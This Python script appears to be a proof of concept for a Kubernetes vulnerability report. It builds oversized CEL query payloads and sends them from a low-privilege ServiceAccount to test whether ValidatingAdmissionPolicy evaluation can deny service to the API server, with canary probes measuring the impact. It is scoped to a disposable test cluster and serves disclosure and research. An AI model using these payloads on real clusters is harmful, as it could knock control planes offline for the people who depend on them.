#!/usr/bin/env python3
"""Least-privilege VAP load test with independent authenticated API canaries.

Runs only against the disposable kind cluster created by the accompanying CI
workflow. The attacker ServiceAccount receives create on this one test CRD
and no read/list/delete privileges. The canary ServiceAccount receives only
the permissions required for health, namespace GET, and dry-run ConfigMap POST.
"""
import argparse
import concurrent.futures
import json
import os
import re
import ssl
import subprocess
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

PREFIX = "https://example.test/?k="
DENIAL = "PoC: all requiredQueryKeys were present; admission denied after the comprehension completed."
REQUIRED_PROBES = ("/readyz", "/livez", "/api/v1/namespaces/default", "server-side-create")
METRIC_NAMES = (
    "process_cpu_seconds_total",
    "process_resident_memory_bytes",
    "go_memstats_alloc_bytes_total",
    "go_memstats_heap_alloc_bytes",
    "go_goroutines",
    "apiserver_flowcontrol_current_executing_requests",
    "apiserver_flowcontrol_current_inqueue_requests",
    "apiserver_flowcontrol_rejected_requests_total",
    "apiserver_flowcontrol_request_wait_duration_seconds_count",
    "apiserver_validating_admission_policy_check_total",
    "apiserver_flowcontrol_request_execution_seconds_count",
)

def run(args, input_text=None, timeout=30, check=True):
    p = subprocess.run(args, input=input_text, capture_output=True, text=True, timeout=timeout)
    if check and p.returncode:
        raise RuntimeError(f"command failed ({p.returncode}): {' '.join(args)}\n{p.stdout}\n{p.stderr}")
    return p

def kubectl(*args, input_text=None, timeout=30, check=True):
    return run(["kubectl", *args], input_text=input_text, timeout=timeout, check=check)

def write_json(path, obj):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj, indent=2, sort_keys=True) + "\n")

def setup_identities(workdir):
    manifest = """apiVersion: v1
kind: ServiceAccount
metadata:
  name: celquery-attacker
  namespace: cel-query-scaled
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: celquery-attacker
  namespace: cel-query-scaled
rules:
- apiGroups: ["example.com"]
  resources: ["celqueries"]
  verbs: ["create"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: celquery-attacker
  namespace: cel-query-scaled
subjects:
- kind: ServiceAccount
  name: celquery-attacker
  namespace: cel-query-scaled
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: celquery-attacker
---
apiVersion: v1
kind: ServiceAccount
metadata:
  name: ordinary-api-canary
  namespace: default
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: ordinary-api-canary
rules:
- apiGroups: [""]
  resources: ["namespaces"]
  verbs: ["get"]
- apiGroups: [""]
  resources: ["configmaps"]
  verbs: ["create"]
- nonResourceURLs: ["/readyz", "/livez"]
  verbs: ["get"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: ordinary-api-canary
subjects:
- kind: ServiceAccount
  name: ordinary-api-canary
  namespace: default
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: ordinary-api-canary
"""
    kubectl("apply", "-f", "-", input_text=manifest)
    attacker_user = "system:serviceaccount:cel-query-scaled:celquery-attacker"
    canary_user = "system:serviceaccount:default:ordinary-api-canary"
    checks = {
        "attacker_create_target_crd": ("create", "celqueries.example.com", "cel-query-scaled", attacker_user),
        "attacker_cannot_get_namespaces": ("get", "namespaces", None, attacker_user),
        "attacker_cannot_get_secrets": ("get", "secrets", "cel-query-scaled", attacker_user),
        "attacker_cannot_delete_target_crd": ("delete", "celqueries.example.com", "cel-query-scaled", attacker_user),
        "canary_get_namespaces": ("get", "namespaces", None, canary_user),
        "canary_create_configmaps": ("create", "configmaps", "default", canary_user),
    }
    authz = {}
    for name, (verb, resource, namespace, user) in checks.items():
        args = ["auth", "can-i", verb, resource, "--as", user]
        if namespace:
            args += ["-n", namespace]
        p = kubectl(*args, check=False)
        authz[name] = (p.stdout.strip().lower() == "yes") if p.returncode == 0 else False
    if not authz.get("attacker_create_target_crd") or authz.get("attacker_cannot_get_namespaces") or authz.get("attacker_cannot_get_secrets") or authz.get("attacker_cannot_delete_target_crd"):
        raise RuntimeError(f"attacker RBAC is not least-privilege as expected: {authz}")
    if not authz.get("canary_get_namespaces") or not authz.get("canary_create_configmaps"):
        raise RuntimeError(f"canary RBAC is insufficient: {authz}")

    attacker_token = kubectl("create", "token", "celquery-attacker", "-n", "cel-query-scaled", "--duration=1h").stdout.strip()
    canary_token = kubectl("create", "token", "ordinary-api-canary", "-n", "default", "--duration=1h").stdout.strip()
    cfg = json.loads(kubectl("config", "view", "--raw", "--minify", "-o", "json").stdout)
    cluster = cfg["clusters"][0]["cluster"]
    server = cluster["server"].rstrip("/")
    ca_data = cluster.get("certificate-authority-data")
    if not ca_data:
        ca_path = cluster.get("certificate-authority")
        if not ca_path:
            raise RuntimeError("kind kubeconfig did not expose a CA")
        ca_bytes = Path(ca_path).read_bytes()
    else:
        import base64
        ca_bytes = base64.b64decode(ca_data)
    ca_file = workdir / "lowpriv-ca.crt"
    ca_file.write_bytes(ca_bytes)
    ctx = ssl.create_default_context(cafile=str(ca_file))

    kubectl("get", "flowschemas", "-o", "json").stdout
    flows = json.loads(kubectl("get", "flowschemas", "-o", "json").stdout)
    pls = json.loads(kubectl("get", "prioritylevelconfigurations", "-o", "json").stdout)
    write_json(workdir / "apf-flowschemas.json", flows)
    write_json(workdir / "apf-prioritylevels.json", pls)

    return {
        "server": server,
        "ssl_context": ctx,
        "attacker_token": attacker_token,
        "canary_token": canary_token,
        "attacker_user": attacker_user,
        "canary_user": canary_user,
        "rbac_checks": authz,
        "flow_schemas": flows,
        "priority_levels": pls,
    }

def api_request(server, token, ctx, method, path, body=None, timeout=5):
    url = server + path
    data = None if body is None else json.dumps(body, separators=(",", ":")).encode()
    headers = {"Authorization": "Bearer " + token, "Accept": "application/json"}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    start = time.perf_counter()
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=timeout) as response:
            payload = response.read(512)
            return {"ok": 200 <= response.status < 300, "status": response.status,
                    "ms": round((time.perf_counter() - start) * 1000, 3),
                    "body": payload.decode(errors="replace")[:160]}
    except urllib.error.HTTPError as e:
        payload = e.read(512)
        return {"ok": False, "status": e.code,
                "ms": round((time.perf_counter() - start) * 1000, 3),
                "body": payload.decode(errors="replace")[:160]}
    except Exception as e:
        return {"ok": False, "status": None,
                "ms": round((time.perf_counter() - start) * 1000, 3),
                "body": type(e).__name__ + ": " + str(e)[:120]}

def canary_probe(identity, path):
    server, token, ctx = identity["server"], identity["canary_token"], identity["ssl_context"]
    if path == "server-side-create":
        body = {"apiVersion":"v1","kind":"ConfigMap",
                "metadata":{"name":"apf-canary-" + str(time.time_ns()),"namespace":"default"},
                "data":{"probe":"dry-run"}}
        return api_request(server, token, ctx, "POST",
                           "/api/v1/namespaces/default/configmaps?dryRun=All", body, timeout=5)
    return api_request(server, token, ctx, "GET", path, timeout=5)

def base36(value):
    alphabet = "0123456789abcdefghijklmnopqrstuvwxyz"
    if value == 0:
        return "0"
    out = []
    while value:
        value, rem = divmod(value, 36)
        out.append(alphabet[rem])
    return "".join(reversed(out))

_UNIQUE_URL_CACHE = {}

def unique_key_url(url_bytes):
    # Build many distinct key/value pairs. The first key is exactly "k", which
    # satisfies every element of requiredQueryKeys. Each getQuery() call must
    # reparse and rematerialize the entire large map.
    cached = _UNIQUE_URL_CACHE.get(url_bytes)
    if cached is not None:
        return cached
    origin = "https://example.test/?"
    parts = ["k=a"]
    raw_len = len(parts[0])
    i = 0
    while True:
        pair = "k" + base36(i) + "=a"
        extra = 1 + len(pair)  # '&' plus pair
        if len(origin) + raw_len + extra > url_bytes:
            break
        parts.append(pair)
        raw_len += extra
        i += 1
    url = origin + "&".join(parts)
    remainder = url_bytes - len(url)
    if remainder == 1:
        url += "&"
    elif remainder >= 2:
        # A final bare key is valid query syntax and fills the remaining bytes.
        url += "&" + ("p" * (remainder - 1))
    if len(url) != url_bytes:
        raise ValueError(f"could not construct exact URL length: {len(url)} != {url_bytes}")
    _UNIQUE_URL_CACHE[url_bytes] = url
    return url

def payload(iterations, url_bytes, name, query_shape):
    if url_bytes > 2_500_000 or not 1 <= iterations <= 50_000:
        raise ValueError("payload bounds invalid")
    if query_shape == "single":
        remain = url_bytes - len(PREFIX)
        if remain < 0 or remain % 3:
            raise ValueError("single-value URL length must fit percent-encoded triplets")
        url = PREFIX + "%61" * (remain // 3)
    elif query_shape == "unique":
        url = unique_key_url(url_bytes)
    else:
        raise ValueError(f"unsupported query shape: {query_shape}")
    obj = {"apiVersion":"example.com/v1","kind":"CELQuery",
           "metadata":{"name":name,"namespace":"cel-query-scaled"},
           "spec":{"targetURL":url,"requiredQueryKeys":["k"] * iterations}}
    data = json.dumps(obj, separators=(",", ":")).encode()
    if len(data) > 3 * 1024 * 1024:
        raise ValueError(f"request exceeds 3 MiB: {len(data)}")
    return url, data

def attack_request(identity, iterations, url_bytes, index, query_shape):
    name = f"lowpriv-{index:02d}-{int(time.time())}"
    url, data = payload(iterations, url_bytes, name, query_shape)
    endpoint = (identity["server"] +
                "/apis/example.com/v1/namespaces/cel-query-scaled/celqueries")
    headers = {"Authorization": "Bearer " + identity["attacker_token"],
               "Accept": "application/json", "Content-Type": "application/json"}
    req = urllib.request.Request(endpoint, data=data, headers=headers, method="POST")
    start = time.perf_counter()
    try:
        with urllib.request.urlopen(req, context=identity["ssl_context"], timeout=100) as response:
            body = response.read(2048).decode(errors="replace")
            return {"name":name,"duration_s":round(time.perf_counter()-start,3),
                    "status":response.status,"denial_message":DENIAL in body,
                    "outcome":"unexpected-success" if 200 <= response.status < 300 else "http-error",
                    "body":body[:800],"request_bytes":len(data),"url_bytes":len(url),"query_shape":query_shape}
    except urllib.error.HTTPError as e:
        body = e.read(2048).decode(errors="replace")
        return {"name":name,"duration_s":round(time.perf_counter()-start,3),
                "status":e.code,"denial_message":DENIAL in body,
                "outcome":"expected-vap-deny" if DENIAL in body else "http-error",
                "body":body[:800],"request_bytes":len(data),"url_bytes":len(url)}
    except Exception as e:
        return {"name":name,"duration_s":round(time.perf_counter()-start,3),
                "status":None,"denial_message":False,
                "outcome":type(e).__name__,"body":str(e)[:400],
                "request_bytes":len(data),"url_bytes":len(url)}

def collect_metrics():
    p = kubectl("get", "--raw", "/metrics", timeout=25, check=False)
    if p.returncode:
        return {"error": (p.stderr or p.stdout).strip()[:1000]}
    lines = []
    summary = {}
    for line in p.stdout.splitlines():
        if line.startswith("#") or not line:
            continue
        name = line.split("{",1)[0].split(None,1)[0]
        if name in METRIC_NAMES or name.startswith("apiserver_validating_admission_policy_check_") or (name.startswith("apiserver_flowcontrol_") and "flow_schema=" in line):
            lines.append(line)
            if name in METRIC_NAMES:
                try:
                    summary[name] = float(line.rsplit(None,1)[1])
                except Exception:
                    pass
    return {"selected":summary,"flowcontrol_series":lines[:500]}

def canary_round(identity, round_no):
    with concurrent.futures.ThreadPoolExecutor(max_workers=len(REQUIRED_PROBES)) as pool:
        futures = {p:pool.submit(canary_probe, identity, p) for p in REQUIRED_PROBES}
        results = {p:f.result() for p,f in futures.items()}
    return {"round":round_no,"unix":time.time(),"probes":results}

def monitor(identity, stop, samples, interval, phase):
    round_no = 0
    while not stop.is_set():
        round_no += 1
        sample = canary_round(identity, round_no)
        sample["phase"] = phase
        samples.append(sample)
        stop.wait(max(0, interval))

def summarize(samples):
    result = {}
    for path in REQUIRED_PROBES:
        items = [s["probes"][path] for s in samples]
        lat = sorted(x["ms"] for x in items if x["ok"])
        result[path] = {
            "samples":len(items),
            "successes":len(lat),
            "failures":len(items)-len(lat),
            "failure_rate":round((len(items)-len(lat))/len(items),4) if items else None,
            "p50_success_ms":lat[len(lat)//2] if lat else None,
            "p95_success_ms":lat[min(len(lat)-1, int(0.95*len(lat)))] if lat else None,
            "max_ms":max((x["ms"] for x in items), default=None),
            "failure_examples":[x for x in items if not x["ok"]][:5],
        }
    all_bad_rounds = []
    for s in samples:
        if all(not s["probes"][p]["ok"] for p in REQUIRED_PROBES):
            all_bad_rounds.append(s["round"])
    return {"per_probe":result,"all_four_failed_rounds":all_bad_rounds}

def docker_state():
    p = run(["docker","inspect","celgetquery-control-plane"],check=False)
    if p.returncode:
        return {"error":p.stderr.strip()}
    x=json.loads(p.stdout)[0]
    state=x.get("State",{})
    return {"status":state.get("Status"),"running":state.get("Running"),
            "restarting":state.get("Restarting"),"oom_killed":state.get("OOMKilled"),
            "exit_code":state.get("ExitCode"),"restart_count":x.get("RestartCount"),
            "started_at":state.get("StartedAt"),"finished_at":state.get("FinishedAt")}

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--workdir",type=Path,required=True)
    ap.add_argument("--concurrency",type=int,default=8)
    ap.add_argument("--iterations",type=int,default=50_000)
    ap.add_argument("--url-bytes",type=int,default=2_499_999)
    ap.add_argument("--query-shape",choices=("single","unique"),default="single")
    ap.add_argument("--interval",type=float,default=1.0)
    ap.add_argument("--recovery-seconds",type=int,default=120)
    args=ap.parse_args()
    if not 1 <= args.concurrency <= 8:
        raise SystemExit("--concurrency must be 1..8")
    args.workdir.mkdir(parents=True,exist_ok=True)

    identity=setup_identities(args.workdir)
    # Verify both token-bearing identities against the live API before loading it.
    preflight={}
    for path in REQUIRED_PROBES:
        preflight[path]=canary_probe(identity,path)
    if not all(x["ok"] for x in preflight.values()):
        write_json(args.workdir/"lowpriv-apf-trial.json",{"preflight":preflight,"rbac":identity["rbac_checks"]})
        raise RuntimeError(f"low-privilege canary preflight failed: {preflight}")
    attacker_no_read=api_request(identity["server"],identity["attacker_token"],identity["ssl_context"],
                                 "GET","/api/v1/namespaces/default",timeout=5)
    if attacker_no_read.get("status") != 403:
        raise RuntimeError(f"attacker unexpectedly has namespace-read access: {attacker_no_read}")

    namespace_snapshot=json.loads(kubectl("get","namespace","cel-query-scaled","-o","json").stdout)
    binding_snapshot=json.loads(kubectl("get","validatingadmissionpolicybinding","cel-query-scaled","-o","json").stdout)
    policy_snapshot=json.loads(kubectl("get","validatingadmissionpolicy","cel-query-scaled","-o","json").stdout)

    # Control preflight: the same identity and VAP must deny a simple URL first.
    simple_preflight=attack_request(identity,1,65_535,-2,"single")
    simple_metrics=collect_metrics()
    if not simple_preflight.get("denial_message"):
        write_json(args.workdir/"lowpriv-apf-trial.json",{
            "environment":{"server_version":json.loads(kubectl("version","-o","json").stdout).get("serverVersion"),
                           "attack_identity":identity["attacker_user"],"canary_identity":identity["canary_user"],
                           "attack_rbac":identity["rbac_checks"],"attacker_namespace_read_probe":attacker_no_read,
                           "namespace":namespace_snapshot,"binding":binding_snapshot,"policy":policy_snapshot},
            "simple_shape_preflight":simple_preflight,"metrics_after_simple_preflight":simple_metrics,
            "conclusion":{"simple_payload_reached_vap_and_was_denied":False,"high_persistent_dos_proven":False}
        })
        print(json.dumps({"simple_shape_preflight":simple_preflight,
                          "conclusion":"STOPPED: even the simple control payload did not hit the expected VAP denial"},indent=2),flush=True)
        return 0

    # Then preflight the exact high-cardinality query shape with one list item.
    # This proves that the many-key URL is accepted/rejected by the same VAP,
    # rather than silently bypassing policy matching or failing at etcd storage.
    shape_preflight=attack_request(identity,1,args.url_bytes,-1,args.query_shape)
    unique_metrics=collect_metrics()
    if not shape_preflight.get("denial_message"):
        write_json(args.workdir/"lowpriv-apf-trial.json",{
            "environment":{"server_version":json.loads(kubectl("version","-o","json").stdout).get("serverVersion"),
                           "attack_identity":identity["attacker_user"],"canary_identity":identity["canary_user"],
                           "attack_rbac":identity["rbac_checks"],"attacker_namespace_read_probe":attacker_no_read,
                           "namespace":namespace_snapshot,"binding":binding_snapshot,"policy":policy_snapshot},
            "simple_shape_preflight":simple_preflight,"high_cardinality_shape_preflight":shape_preflight,
            "metrics_after_simple_preflight":simple_metrics,"metrics_after_unique_preflight":unique_metrics,
            "conclusion":{"simple_payload_reached_vap_and_was_denied":True,
                          "high_cardinality_payload_reached_vap_and_was_denied":False,
                          "high_persistent_dos_proven":False}
        })
        print(json.dumps({"simple_shape_preflight":simple_preflight,
                          "high_cardinality_shape_preflight":shape_preflight,
                          "conclusion":"STOPPED: high-cardinality payload did not produce expected VAP denial"},indent=2),flush=True)
        return 0

    before=collect_metrics()
    baseline=[]
    baseline_stop=threading.Event()
    t=threading.Thread(target=monitor,args=(identity,baseline_stop,baseline,args.interval,"baseline"),daemon=True)
    t.start()
    time.sleep(8)
    baseline_stop.set(); t.join(timeout=15)

    during=[]
    stop=threading.Event()
    monitor_thread=threading.Thread(target=monitor,args=(identity,stop,during,args.interval,"attack"),daemon=True)
    monitor_thread.start()
    started=time.perf_counter()
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as pool:
        futures=[pool.submit(attack_request,identity,args.iterations,args.url_bytes,i,args.query_shape)
                 for i in range(args.concurrency)]
        attack_results=[f.result() for f in futures]
    attack_elapsed=round(time.perf_counter()-started,3)
    stop.set(); monitor_thread.join(timeout=20)
    after_attack_metrics=collect_metrics()
    state_after_attack=docker_state()

    # Do not reset or restart the API server. Observe whether it heals on its own.
    recovery=[]
    recovered_at=None
    consecutive=0
    start_recovery=time.perf_counter()
    deadline=start_recovery+args.recovery_seconds
    while time.perf_counter() < deadline:
        row=canary_round(identity,len(recovery)+1)
        row["phase"]="recovery"
        recovery.append(row)
        if all(row["probes"][p]["ok"] for p in REQUIRED_PROBES):
            consecutive += 1
            if consecutive >= 5:
                recovered_at=round(time.perf_counter()-start_recovery,3)
                break
        else:
            consecutive=0
        time.sleep(args.interval)

    after_recovery_metrics=collect_metrics()
    state_after_recovery=docker_state()
    baseline_summary=summarize(baseline)
    during_summary=summarize(during)
    recovery_summary=summarize(recovery)
    attack_denied=sum(1 for x in attack_results if x.get("denial_message"))
    strict_attack_outage=(len(during_summary["all_four_failed_rounds"]) >= 3)
    strict_persistent_outage=(recovered_at is None and len(recovery_summary["all_four_failed_rounds"]) >= 3
                              and state_after_recovery.get("running") is False
                              and state_after_recovery.get("restart_count",0)==0)
    result={
      "environment":{"server_version":json.loads(kubectl("version","-o","json").stdout).get("serverVersion"),
                     "cluster":"disposable kind cluster; one kube-apiserver; GitHub-hosted CI",
                     "attack_identity":identity["attacker_user"],
                     "canary_identity":identity["canary_user"],
                     "attack_identity_is_system_masters":False,
                     "attack_rbac":identity["rbac_checks"],
                     "attacker_namespace_read_probe":attacker_no_read,
                     "apf_flow_schemas":identity["flow_schemas"],
                     "namespace":namespace_snapshot,"binding":binding_snapshot,"policy":policy_snapshot,
                     "apf_priority_levels":identity["priority_levels"]},
      "configuration":{"concurrency":args.concurrency,"iterations_per_request":args.iterations,
                       "url_bytes":args.url_bytes,"raw_query_bytes":args.url_bytes-len("https://example.test/?"),
                       "query_shape":args.query_shape,
                       "request_limit_bytes":3*1024*1024,"monitor_interval_seconds":args.interval,
                       "recovery_observation_limit_seconds":args.recovery_seconds},
      "preflight_canaries":preflight,
      "high_cardinality_shape_preflight":shape_preflight,
      "baseline":{"summary":baseline_summary,"samples":baseline},
      "attack":{"elapsed_seconds":attack_elapsed,"requests":attack_results,
                "denial_responses":attack_denied,"canary_summary":during_summary,"canary_samples":during},
      "metrics":{"before":before,"after_attack":after_attack_metrics,"after_recovery":after_recovery_metrics},
      "control_plane_state":{"after_attack":state_after_attack,"after_recovery":state_after_recovery},
      "recovery":{"elapsed_seconds":round(time.perf_counter()-start_recovery,3),
                  "recovered_without_restart":recovered_at is not None,
                  "seconds_to_five_consecutive_successful_rounds":recovered_at,
                  "summary":recovery_summary,"samples":recovery},
      "conclusion":{"ordinary_authenticated_canary_failures_during_attack":
                     sum(v["failures"] for v in during_summary["per_probe"].values()),
                    "ordinary_authenticated_canary_failure_rates_during_attack":
                     {k:v["failure_rate"] for k,v in during_summary["per_probe"].items()},
                    "strict_total_outage_during_attack":strict_attack_outage,
                    "strict_persistent_service_failure_after_attack":strict_persistent_outage,
                    "high_persistent_dos_proven":strict_persistent_outage}
    }
    write_json(args.workdir/"lowpriv-apf-trial.json",result)
    print(json.dumps({"result_file":str(args.workdir/"lowpriv-apf-trial.json"),
                      "attack_elapsed_seconds":attack_elapsed,
                      "attack_denial_responses":attack_denied,
                      "baseline_canaries":baseline_summary["per_probe"],
                      "during_attack_canaries":during_summary["per_probe"],
                      "recovery_seconds":recovered_at,
                      "server_state_after_recovery":state_after_recovery,
                      "conclusion":result["conclusion"]},indent=2),flush=True)
    # This is an evidence-collection test, not a workflow pass/fail based on the
    # desired severity. Negative results must be preserved as evidence too.
    return 0

if __name__=="__main__":
    raise SystemExit(main())
